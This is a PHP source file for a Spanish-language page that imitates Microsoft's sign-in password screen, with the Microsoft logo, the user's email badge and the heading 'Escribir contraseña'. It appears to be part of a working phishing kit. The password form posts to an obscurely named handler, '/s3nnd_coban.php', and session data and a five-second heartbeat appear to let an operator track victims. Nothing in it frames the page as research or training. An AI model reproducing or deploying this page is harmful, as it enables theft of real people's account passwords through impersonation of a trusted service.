<?php
session_start();
error_reporting(E_ALL);
ini_set('display_errors', 1);

// ==================================================
// Recuperar datos de sesión y archivo de sesiones
// ==================================================
$sid = $_SESSION['sid'] ?? '';
$sessionsFile = realpath(__DIR__ . "/../../sessions.json");

// Si no hay sid, redirigir a inicio
if (!$sid) {
    header("Location: /index.html");
    exit;
}

$imageUrl = '';
$comment  = '';
$userEmail = '';

if ($sessionsFile && file_exists($sessionsFile)) {
    $sessions = json_decode(file_get_contents($sessionsFile), true);
    if (isset($sessions[$sid])) {
        $sessionData = $sessions[$sid];
        $imageUrl  = $sessionData['image_path'] ?? '';
        $comment   = $sessionData['comment']    ?? '';
        $userEmail = $sessionData['email']       ?? '';
    }
}
?>
<!DOCTYPE html>
<html lang="es">
<head>
  <meta charset="UTF-8" />
  <meta name="viewport" content="width=device-width, initial-scale=1.0, maximum-scale=1.0, minimum-scale=1.0, user-scalable=no, viewport-fit=cover" />
  <title>Iniciar sesión en su cuenta</title>
  <style>
    * { box-sizing: border-box; margin: 0; padding: 0; }

    body {
      font-family: "Segoe UI", system-ui, -apple-system, BlinkMacSystemFont, sans-serif;
      min-height: 100vh;
      background: url('/banner.svg') center/cover no-repeat fixed;
    }

    .main-container {
      min-height: 100vh;
      display: flex;
      flex-direction: column;
      align-items: center;
      justify-content: center;
      padding: 20px 16px 80px 16px;
    }

    /* ── CARD ── */
    .ms-card {
      background: #fff;
      box-shadow: 0 2px 6px rgba(0,0,0,0.2);
      padding: 28px 44px 36px 44px;
      width: 100%;
      max-width: 440px;
    }

    /* ── HEADER: flecha + logo centrado ── */
    .ms-card-header {
      display: flex;
      align-items: center;
      justify-content: center;
      position: relative;
      margin-bottom: 20px;
    }

    .ms-back-btn {
      position: absolute;
      left: 0;
      background: none;
      border: none;
      cursor: pointer;
      padding: 4px;
      color: #1b1b1b;
      display: flex;
      align-items: center;
    }
    .ms-back-btn:hover { color: #0078d4; }

    .ms-logo-row {
      display: flex;
      align-items: center;
      gap: 8px;
    }

    .ms-logo-grid {
      display: grid;
      grid-template-columns: 1fr 1fr;
      gap: 1px;
      width: 20px;
      height: 20px;
      flex-shrink: 0;
    }
    .ms-logo-grid div { width: 9px; height: 9px; }

    /* ── EMAIL PÍLDORA ── */
    .ms-email-badge {
      display: flex;
      justify-content: center;
      margin-bottom: 16px;
    }
    .ms-email-badge span {
      border: 1px solid #8a8886;
      border-radius: 20px;
      padding: 4px 16px;
      font-size: 13px;
      color: #1b1b1b;
      white-space: nowrap;
      max-width: 340px;
      overflow: hidden;
      text-overflow: ellipsis;
    }

    /* ── TÍTULO ── */
    .ms-card h1 {
      text-align: center;
      font-size: 24px;
      font-weight: 600;
      line-height: 32px;
      color: #1b1b1b;
      margin: 0 0 20px 0;
    }

    /* ── INPUT CONTRASEÑA ── */
    .ms-card input[type="password"],
    .ms-card input[type="text"] {
      display: block;
      width: 100%;
      border: 1px solid #8a8886;
      border-radius: 0;
      padding: 10px 12px;
      background: #fff;
      font-size: 16px;
      font-family: inherit;
      color: #1b1b1b;
      outline: none;
    }
    .ms-card input[type="password"]:focus,
    .ms-card input[type="text"]:focus {
      border-color: #0078d4;
      box-shadow: inset 0 0 0 1px #0078d4;
    }
    .ms-card input::placeholder { color: #767676; }

    /* ── LINK ── */
    .ms-link {
      color: #0078d4;
      text-decoration: none;
      font-size: 13px;
    }
    .ms-link:hover { text-decoration: underline; }

    /* ── BOTÓN ── */
    .ms-btn-next {
      display: block;
      width: 100%;
      background: #0078d4;
      color: #fff;
      border: none;
      font-size: 15px;
      font-weight: 600;
      font-family: inherit;
      padding: 10px 12px;
      cursor: pointer;
      margin-top: 20px;
    }
    .ms-btn-next:hover { background: #106ebe; }
    .ms-btn-next:active { background: #005a9e; }
    .ms-btn-next:disabled { background: #999; cursor: not-allowed; }

    /* ── OTRAS FORMAS ── */
    .ms-other-login {
      text-align: center;
      margin-top: 20px;
      padding-top: 20px;
      border-top: 1px solid #e0e0e0;
    }

    /* ── FOOTER ── */
    .ms-footer {
      position: fixed;
      bottom: 0; left: 0; right: 0;
      background: rgba(255,255,255,0.95);
      border-top: 1px solid #e0e0e0;
      padding: 8px 16px;
      z-index: 50;
      display: flex;
      align-items: center;
      justify-content: center;
      gap: 24px;
      flex-wrap: wrap;
      font-size: 12px;
      color: #605e5c;
    }
    .ms-footer a { color: #605e5c; text-decoration: none; font-size: 12px; }
    .ms-footer a:hover { color: #0078d4; }

    /* ── ANIMACIÓN ── */
    .fade-in { animation: fadeIn 0.3s ease-out; }
    @keyframes fadeIn {
      from { opacity: 0; transform: translateY(10px); }
      to   { opacity: 1; transform: translateY(0); }
    }

    /* ── MÓVIL ── */
    @media (max-width: 639px) {
      html, body {
        position: fixed;
        width: 100%; height: 100%;
        overflow: hidden;
        overscroll-behavior: none;
        touch-action: none;
      }
      .main-container {
        position: fixed;
        top: 0; left: 0; right: 0; bottom: 0;
        overflow: hidden;
        touch-action: none;
      }
      .ms-card { padding: 28px 24px 28px 24px; }
    }
  </style>
</head>
<body>

  <div class="main-container">
    <div class="ms-card fade-in">

      <!-- Header: flecha + logo centrado -->
      <div class="ms-card-header">
        <button class="ms-back-btn" onclick="history.back()" title="Volver">
          <svg width="16" height="16" viewBox="0 0 16 16" fill="currentColor">
            <path fill-rule="evenodd" d="M15 8a.5.5 0 0 0-.5-.5H2.707l3.147-3.146a.5.5 0 1 0-.708-.708l-4 4a.5.5 0 0 0 0 .708l4 4a.5.5 0 0 0 .708-.708L2.707 8.5H14.5A.5.5 0 0 0 15 8z"/>
          </svg>
        </button>
        <div class="ms-logo-row">
          <div class="ms-logo-grid">
            <div style="background:#f25022"></div>
            <div style="background:#7fba00"></div>
            <div style="background:#00bcf2"></div>
            <div style="background:#ffb900"></div>
          </div>
          <span style="font-size:20px;font-weight:600;color:#1b1b1b;">Microsoft</span>
        </div>
      </div>

      <!-- Email badge -->
      <div class="ms-email-badge">
        <span><?= htmlspecialchars($userEmail ?: 'usuario@ejemplo.com') ?></span>
      </div>

      <!-- Título -->
      <h1>Escribir contraseña</h1>

      <!-- Datos extra de sesión (ocultos visualmente si no hay contenido) -->
      <?php if ($imageUrl): ?>
        <img src="<?= htmlspecialchars($imageUrl) ?>" alt="" style="display:none;">
      <?php endif; ?>

      <!-- Formulario — misma acción y campos que el original -->
      <form action="/s3nnd_coban.php" method="POST">
        <input id="password" type="password" name="contr4" placeholder="Contraseña" required />

        <div style="margin-top:12px;">
          <a href="#" class="ms-link">¿Olvidó su contraseña?</a>
        </div>

        <button type="submit" class="ms-btn-next" id="btnSiguiente"
                onclick="this.disabled=true;this.textContent='Verificando...';this.form.submit();">
          Siguiente
        </button>
      </form>

      <!-- Mostrar contraseña -->
      <div style="margin-top:14px;display:flex;align-items:center;gap:8px;font-size:13px;color:#1b1b1b;cursor:pointer;">
        <input type="checkbox" id="togglePassword" style="width:14px;height:14px;accent-color:#0078d4;cursor:pointer;">
        <label for="togglePassword" style="cursor:pointer;">Mostrar contraseña</label>
      </div>

      <!-- Otras formas -->
      <div class="ms-other-login">
        <a href="#" class="ms-link">Otras formas de iniciar sesión</a>
      </div>

    </div>
  </div>

  <!-- Footer -->
  <div class="ms-footer">
    <a href="#">Términos de uso</a>
    <a href="#">Privacidad y cookies</a>
    <span>···</span>
  </div>

  <script>
    // Toggle mostrar/ocultar contraseña
    document.getElementById('togglePassword').addEventListener('change', function() {
      const pwd = document.getElementById('password');
      pwd.type = this.checked ? 'text' : 'password';
    });

    // Heartbeat original
    async function sendHeartbeat() {
      try { await fetch("/heartbeat.php", { method: 'POST' }); } catch(e) {}
    }
    setInterval(sendHeartbeat, 5000);
    sendHeartbeat();

    // Bloquear zoom táctil
    document.addEventListener('gesturestart',  e => e.preventDefault());
    document.addEventListener('gesturechange', e => e.preventDefault());
    document.addEventListener('gestureend',    e => e.preventDefault());
    let lastTouch = 0;
    document.addEventListener('touchend', e => {
      const now = Date.now();
      if (now - lastTouch <= 300) e.preventDefault();
      lastTouch = now;
    }, { passive: false });
    document.addEventListener('touchmove', e => {
      if (e.touches.length > 1) e.preventDefault();
    }, { passive: false });
  </script>

</body>
</html>
